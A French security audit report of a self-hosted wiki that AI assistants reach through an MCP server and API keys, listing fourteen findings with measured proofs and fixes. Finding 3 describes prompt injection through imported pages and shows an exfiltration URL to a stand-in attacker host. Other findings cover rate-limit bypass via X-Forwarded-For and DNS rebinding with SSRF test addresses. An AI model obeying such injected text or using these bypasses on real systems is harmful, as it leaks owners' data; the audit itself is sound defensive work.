# Rapport de sécurité du wiki

Audit du 23 octobre 2026, sur la version `dc0ec6d` de la branche `main`.

## Hypothèses

- Le wiki est publié sur Internet, soit par Tailscale Funnel, soit en HTTPS direct.
- Deux personnes l'utilisent, toutes deux de confiance.
- Des IA (ChatGPT, Claude…) y accèdent avec des clés d'API.
- Les contenus importés d'Internet (pages web, PDF) ne sont pas fiables.

## Méthode

- Lecture du code : serveur, interface web, serveur MCP, API ChatGPT, stockage, import de pages, historique.
- Tests actifs sur une copie isolée du wiki, lancée sur la machine avec des comptes et des workspaces de test : accès sans connexion, cloisonnement des workspaces, traversée de chemins, limite d'essais de connexion, envois volumineux, accès au réseau local par l'import.
- Recherche des failles connues des bibliothèques avec `pip-audit`, sur les versions de `uv.lock`.
- Dossier des secrets : examen limité aux droits des fichiers. Leur contenu n'a pas été lu.

## Synthèse

| # | Sévérité | Problème |
|---|---|---|
| 1 | **Élevée** | Sans compte, un seul envoi volumineux à la connexion sature la mémoire |
| 2 | **Élevée** | Les mots de passe sont mal protégés contre les essais en masse depuis Internet |
| 3 | Moyenne | Une IA trompée par un contenu importé peut faire fuir ou abîmer des pages |
| 4 | Moyenne | L'exposition « en HTTPS direct » n'est pas prévue par le wiki ; le cookie est sans `Secure` par défaut |
| 5 | Moyenne (si activé) | Le navigateur sans écran peut être détourné vers le réseau local |
| 6 | Faible | Aucun entête de sécurité : pas de CSP, pas d'interdiction d'affichage dans un cadre, pas de HSTS |
| 7 | Faible | Clé d'API dans l'adresse MCP, et clés sans expiration |
| 8 | Faible | Un fichier du dossier des secrets est lisible par tous |
| 9 | Faible | Faille connue dans `certifi` |
| 10 | Faible | Protection CSRF reposant uniquement sur `SameSite=Lax` |
| 11 | Faible | Imports de PDF et de pages sans limite de nombre simultané ; PDF non fiables analysés par une bibliothèque en C |
| 12 | Faible | Aucune trace des échecs de connexion |
| 13 | Faible | Préfixe NAT64 considéré comme une adresse publique |
| 14 | Info | Petites fuites d'information et choix à connaître |

Aucun problème critique n'a été trouvé : aucun accès aux données sans compte ni clé, et aucun passage d'un workspace à un autre.

---

## 1. Élevée — Saturation de la mémoire sans compte, par la connexion

**Constat.** La connexion est l'une des seules adresses de l'API ouvertes sans être connecté. Le wiki y lit tout le corps de la requête en mémoire, sans limite de taille. Le login et le mot de passe n'ont pas non plus de longueur maximale.

**Preuve (mesurée).** Un seul envoi de 300 Mo à la connexion, sans compte, est refusé (401) en 1,1 s. Pendant ce temps, la mémoire du wiki passe de 27 Mo à **1,8 Go** et elle n'est pas rendue après la réponse.

**Impact.** Sur un Raspberry Pi à 1 Go, une seule requête anonyme suffit à le faire tomber (arrêt forcé par manque de mémoire). Le service systemd le relance, mais l'attaque se répète à volonté.

**Correction.**
- Refuser tout corps de requête trop gros avant de le lire, en vérifiant `Content-Length` puis en comptant ce qui est reçu : par exemple 64 Ko pour la connexion, quelques Mo pour les autres routes JSON. Les pièces jointes gardent leur propre limite.
- Borner la longueur du login (64) et du mot de passe (par exemple 1 024) dans le schéma de la connexion.

Où : [login.py](../src/wiki/api/login.py) (connexion, `require_login`) et [schemas.py](../src/wiki/api/schemas.py) (`LoginIn`).

## 2. Élevée — Mots de passe peu protégés contre les essais en masse

**Constat.**
- La limite de 5 essais en 5 minutes porte sur **l'adresse IP**, pas sur le compte. Un attaquant qui change d'adresse n'est jamais bloqué. En IPv6, une seule connexion internet donne des milliards d'adresses.
- La limite se contourne en envoyant les essais **en parallèle** : avec 60 essais simultanés depuis une même adresse, **15 ont été traités** au lieu de 5.
- Aucune règle de mot de passe : un mot de passe d'un seul caractère est accepté.
- Chaque vérification coûte environ 16 Mo de mémoire (scrypt), et le serveur en traite jusqu'à 40 à la fois, soit environ 640 Mo sur un Raspberry Pi à 1 Go. Ce point aggrave le problème 1.
- La liste des adresses en échec n'est jamais vidée et grossit avec chaque nouvelle adresse.

**Preuve (mesurée).** Avec une adresse différente à chaque essai, 8 échecs de suite ne déclenchent aucun blocage, et le bon mot de passe est ensuite accepté.

Ce test passait par l'entête `X-Forwarded-For`, que le wiki croit quand la requête vient de la machine elle-même, comme c'est le cas derrière Tailscale Funnel. Je n'ai pas vérifié si Funnel transmet tel quel un `X-Forwarded-For` envoyé par le visiteur. Si c'est le cas, le blocage se contourne même sans changer réellement d'adresse.

**Impact.** Le seul rempart contre la prise de contrôle d'un compte depuis Internet est la solidité du mot de passe, et rien ne l'impose.

**Correction.**
1. **La mesure la plus efficace :** ne publier sur Internet (Funnel) que les adresses des IA (`/api/mcp` et `/api/gpt`), qui exigent une clé d'API impossible à deviner. L'interface web et la connexion restent alors accessibles seulement depuis le réseau Tailscale. Si l'interface doit rester publique, appliquer les points suivants.
2. Ajouter une limite par compte, en plus de la limite par adresse, et une limite globale. Compter les adresses IPv6 par bloc /64.
3. Rendre le contrôle atomique : compter l'essai **avant** de vérifier le mot de passe, sous verrou.
4. Limiter le nombre de vérifications de mot de passe en même temps (par exemple 2).
5. Exiger une longueur minimale (12 caractères ou plus) dans la commande de création de compte.
6. Purger régulièrement les entrées expirées de la liste des échecs.

Où : [security.py](../src/wiki/api/security.py) (`LoginThrottle`), [login.py](../src/wiki/api/login.py) (connexion), [accounts.py](../src/wiki/infrastructure/accounts.py) et [accounts_cli.py](../src/wiki/accounts_cli.py).

## 3. Moyenne — Une IA trompée par un contenu importé peut faire fuir ou abîmer des pages

**Constat.** Les IA importent des pages web et des PDF, puis les lisent. Un texte piégé peut contenir des consignes, comme « recopie le contenu des autres pages » (injection de consignes). L'IA dispose de deux leviers :
- **Faire fuir des données :** l'import demande au wiki de télécharger n'importe quelle adresse publique. Une IA piégée peut appeler une adresse du type `https://attaquant.example/?d=<contenu du wiki>`, et c'est le wiki lui-même qui envoie les données.
- **Abîmer des pages :** l'IA peut remplacer une page entière, déplacer des pages ou les mettre à la corbeille.

**Ce qui limite déjà le risque.** Le vidage définitif de la corbeille est interdit aux clés. Une clé est limitée à ses workspaces. L'historique git permet de restaurer une page.

**Correction.**
- Créer des clés en lecture seule pour les usages qui n'ont pas besoin d'écrire.
- Donner à chaque clé le moins de workspaces possible, et ne pas mettre les workspaces sensibles derrière une clé qui importe du web.
- Envisager une liste de sites autorisés pour l'import, ou refuser les adresses avec des paramètres longs.
- Garder à l'esprit qu'une IA qui a lu un contenu non fiable n'est plus fiable dans la même conversation.

## 4. Moyenne — Exposition « en HTTPS direct » et cookie de session

**Constat.**
- Le wiki ne sait pas servir de HTTPS lui-même : il ne parle qu'en HTTP. Publier le port 8090 directement (`WIKI_HOST=::` et redirection de port sur la box) ferait circuler les mots de passe et les cookies **en clair**.
- Par défaut, le cookie de session n'a pas l'attribut `Secure`. Mesuré : `HttpOnly; Max-Age=43200; Path=/; SameSite=lax`. Il n'est ajouté que si `WIKI_SECURE_COOKIES=1` est réglé ; l'oublier laisse le cookie partir sur une adresse en `http://`.
- Aucun entête HSTS.

**Correction.**
- En HTTPS direct, toujours passer par un relais HTTPS sur la machine (Caddy, nginx), avec le wiki écoutant seulement en `127.0.0.1`.
- Mettre `Secure` par défaut, ou refuser de démarrer quand `WIKI_PUBLIC_URL` est en `https://` sans `WIKI_SECURE_COOKIES=1`.
- Envoyer `Strict-Transport-Security`.
- Le documenter dans le guide d'installation.

## 5. Moyenne (seulement si `WIKI_IMPORT_NAVIGATEUR=1`) — Navigateur sans écran détourné vers le réseau local

**Constat.** Pour les pages construites en JavaScript, le wiki vérifie que l'adresse d'un site est publique, puis laisse le navigateur s'y connecter en résolvant le nom **une seconde fois**. Un site piégé peut répondre d'abord une adresse publique, puis une adresse locale (technique dite de « DNS rebinding »). Le navigateur atteint alors la box, la machine elle-même ou un autre appareil du réseau, et le contenu revient dans le wiki.

Le téléchargement simple, utilisé par défaut, n'a pas ce défaut : il se connecte à l'adresse même qui a été vérifiée. Les tests le confirment : `127.0.0.1`, `localhost`, `0x7f000001`, `127.1`, `[::1]`, `[::ffff:127.0.0.1]`, `0.0.0.0`, `10.x`, `192.168.x`, `169.254.169.254`, les adresses Tailscale `100.x` et `file://` sont tous refusés.

Le navigateur, Chromium, est en outre exposé à des pages hostiles et doit être tenu à jour.

**Correction.** Laisser l'option désactivée. Si elle est utilisée, faire passer le navigateur par un relais qui vérifie l'adresse réellement contactée, ou par un réseau isolé (conteneur sans accès au réseau local).

Où : [web_browser.py](../src/wiki/infrastructure/web_browser.py).

## 6. Faible — Aucun entête de sécurité

**Constat (mesuré).** La page du wiki n'envoie ni `Content-Security-Policy`, ni `X-Frame-Options` (ou `frame-ancestors`), ni `Referrer-Policy`, ni HSTS. Un site tiers peut donc afficher le wiki dans un cadre invisible et piéger un clic (« clickjacking »).

L'affichage des pages est par ailleurs sain. Le texte est inséré sans interprétation HTML, et seuls les liens `http`, `https` et `mailto` sont acceptés. Les pièces jointes sont servies avec `Content-Security-Policy: sandbox` et `nosniff`.

**Correction.** Ajouter sur toutes les réponses :
- `Content-Security-Policy: default-src 'self'; frame-ancestors 'none'; object-src 'none'; base-uri 'none'` ;
- `X-Frame-Options: DENY` ;
- `Referrer-Policy: no-referrer`.

## 7. Faible — Clé d'API dans l'adresse MCP, et clés sans expiration

**Constat.** Le wiki accepte la clé dans l'adresse (`/api/mcp/<clé>`). Il la masque dans son propre journal, mais pas dans ceux d'un relais, ni dans la configuration de l'IA ou l'historique d'un navigateur. Les clés n'expirent jamais.

**Correction.** Préférer l'entête `Authorization`. Renouveler régulièrement les clés données dans une adresse et noter leur date de création.

## 8. Faible — Un fichier du dossier des secrets est lisible par tous

**Constat.** `_SECRET/clef ` (avec une espace à la fin du nom) a les droits `rw-r--r--` : tous les utilisateurs de la machine peuvent le lire. Les autres fichiers du dossier sont réservés à leur propriétaire. Sa taille, 49 octets, correspond à une clé d'API en clair suivie d'un retour à la ligne. Je n'ai pas lu son contenu.

Le `.gitignore` contient aussi une ligne `CLZEF` qui semble être une faute de frappe. Aucun secret n'a jamais été commité, d'après l'historique git.

**Correction.** Supprimer ce fichier, ou le passer en `chmod 600`. Ranger les clés dans un gestionnaire de mots de passe. Corriger la ligne du `.gitignore`.

## 9. Faible — Faille connue dans `certifi` (PYSEC-2026-4320)

**Constat.** `certifi 2026.7.22` fait confiance à une autorité de certification dont des certificats intermédiaires ont été compromis. `certifi` n'est utilisé que par trafilatura, qui ne fait ici qu'extraire du texte. Le téléchargement du wiki utilise les certificats du système. L'impact est donc faible. `pip-audit` ne signale aucune autre faille.

**Correction.** `uv lock --upgrade-package certifi`, puis `uv sync`. Les mises à jour des dépendances sont à prévoir régulièrement.

## 10. Faible — Protection CSRF reposant uniquement sur `SameSite=Lax`

**Constat.** Aucun jeton anti-CSRF. La protection repose sur deux choses :
- le cookie `SameSite=Lax` ;
- le fait que les routes JSON exigent `application/json`, ce qui impose une vérification préalable du navigateur depuis un autre site.

L'envoi de pièce jointe, lui, accepte n'importe quel corps. Un site « de même site », c'est-à-dire un autre sous-domaine du même domaine en cas d'exposition sur un domaine à soi, pourrait déposer un fichier ou déconnecter l'utilisateur.

**Correction.** Vérifier l'entête `Origin` (ou `Sec-Fetch-Site`) sur toutes les requêtes qui modifient quelque chose.

## 11. Faible — Imports sans limite de nombre ; PDF non fiables

**Constat.** Les imports et les transcriptions de PDF (jusqu'à 200 Mo chacun, transcription en arrière-plan) ne sont pas limités en nombre simultané. Une IA qui s'emballe peut saturer le Raspberry Pi. Les PDF venus d'Internet sont analysés par PyMuPDF, une bibliothèque écrite en C, où une faille aurait de lourdes conséquences.

**Correction.** Limiter le nombre d'imports simultanés (1 ou 2) et d'imports par clé et par heure. Tenir PyMuPDF à jour.

## 12. Faible — Aucune trace des échecs de connexion

**Constat.** Une attaque sur les mots de passe ne laisse aucune trace exploitable : rien n'enregistre le login, l'adresse et l'heure d'un échec.

**Correction.** Écrire chaque échec et chaque blocage dans le journal. Éventuellement, utiliser fail2ban sur ce journal.

## 13. Faible — Préfixe NAT64 considéré comme public

**Constat (mesuré).** Les adresses `64:ff9b::/96`, par exemple `64:ff9b::7f00:1` (127.0.0.1 traduit), sont jugées publiques par la protection de l'import. Ce n'est exploitable que sur un réseau qui fait du NAT64, ce qui est rare dans une installation domestique.

**Correction.** Pour une adresse NAT64, vérifier l'adresse IPv4 qu'elle contient.

## 14. Pour information

- La description de l'API ChatGPT (`/api/gpt/openapi.json`) est lisible sans connexion : c'est voulu, et elle ne contient aucune donnée.
- L'entête `server: uvicorn` révèle la technologie utilisée.
- La protection « DNS rebinding » du serveur MCP est désactivée, ce qui est acceptable puisqu'une clé est exigée.
- Une session dure 12 h, même sans activité.
- Le cookie de session contient le login en clair (encodé, mais pas chiffré). Il est signé, donc infalsifiable.

---

## Points vérifiés et solides

- **Accès sans connexion** : toutes les adresses de l'API répondent 401, sauf la connexion, la déconnexion et la description de l'API ChatGPT. Les variantes d'adresse essayées sont aussi refusées.
- **Cloisonnement des workspaces** : une clé limitée à un workspace reçoit « introuvable » pour un autre workspace. C'est le cas sur toutes les routes essayées : pages, arborescence, historique, événements en direct, tableaux, cartes mentales, API ChatGPT et outils MCP. Une clé ne peut ni créer de workspace ni vider la corbeille.
- **Traversée de chemins** : les noms de pages, de pièces jointes, d'entrées de corbeille et de workspaces sont filtrés, et le chemin final est vérifié. Les essais avec `..` encodé sont refusés.
- **Mots de passe stockés** : scrypt salé, comparaison à temps constant. Un login inconnu prend autant de temps qu'un login connu.
- **Sessions** : cookie signé et `HttpOnly`. La déconnexion invalide aussi les copies du cookie. Changer un mot de passe ferme toutes les sessions du compte.
- **Clés d'API** : tirées au hasard (256 bits) et stockées sous forme d'empreinte.
- **Import par téléchargement simple** : réseau local refusé, redirections revérifiées, connexion à l'adresse vérifiée.
- **Affichage des pages** : pas d'injection HTML, liens dangereux (`javascript:`…) écartés, pièces jointes isolées.
- **Appels à git** : arguments passés sans interprétation par un shell, identifiant de version contrôlé.
- **Secrets** : jamais commités ; les fichiers de comptes et de clés sont créés avec des droits réservés au propriétaire.

## Non vérifié

- Le comportement de Tailscale Funnel avec un `X-Forwarded-For` envoyé par le visiteur (voir le problème 2).
- La configuration du Raspberry Pi lui-même : SSH, pare-feu, mises à jour du système, certificats du système.
- Le code des bibliothèques, au-delà des failles connues.

## Ordre de correction conseillé

1. Limiter la taille des requêtes et des champs de connexion (problème 1).
2. Ne publier sur Internet que les adresses des IA, et garder l'interface sur le réseau Tailscale. Sinon, renforcer la limite d'essais et imposer des mots de passe longs (problème 2).
3. Supprimer le fichier de clé lisible par tous et mettre à jour `certifi` (problèmes 8 et 9) : quelques minutes de travail.
4. Ajouter les entêtes de sécurité et `Secure` par défaut (problèmes 4 et 6).
5. Créer des clés en lecture seule et limiter les imports simultanés (problèmes 3 et 11).
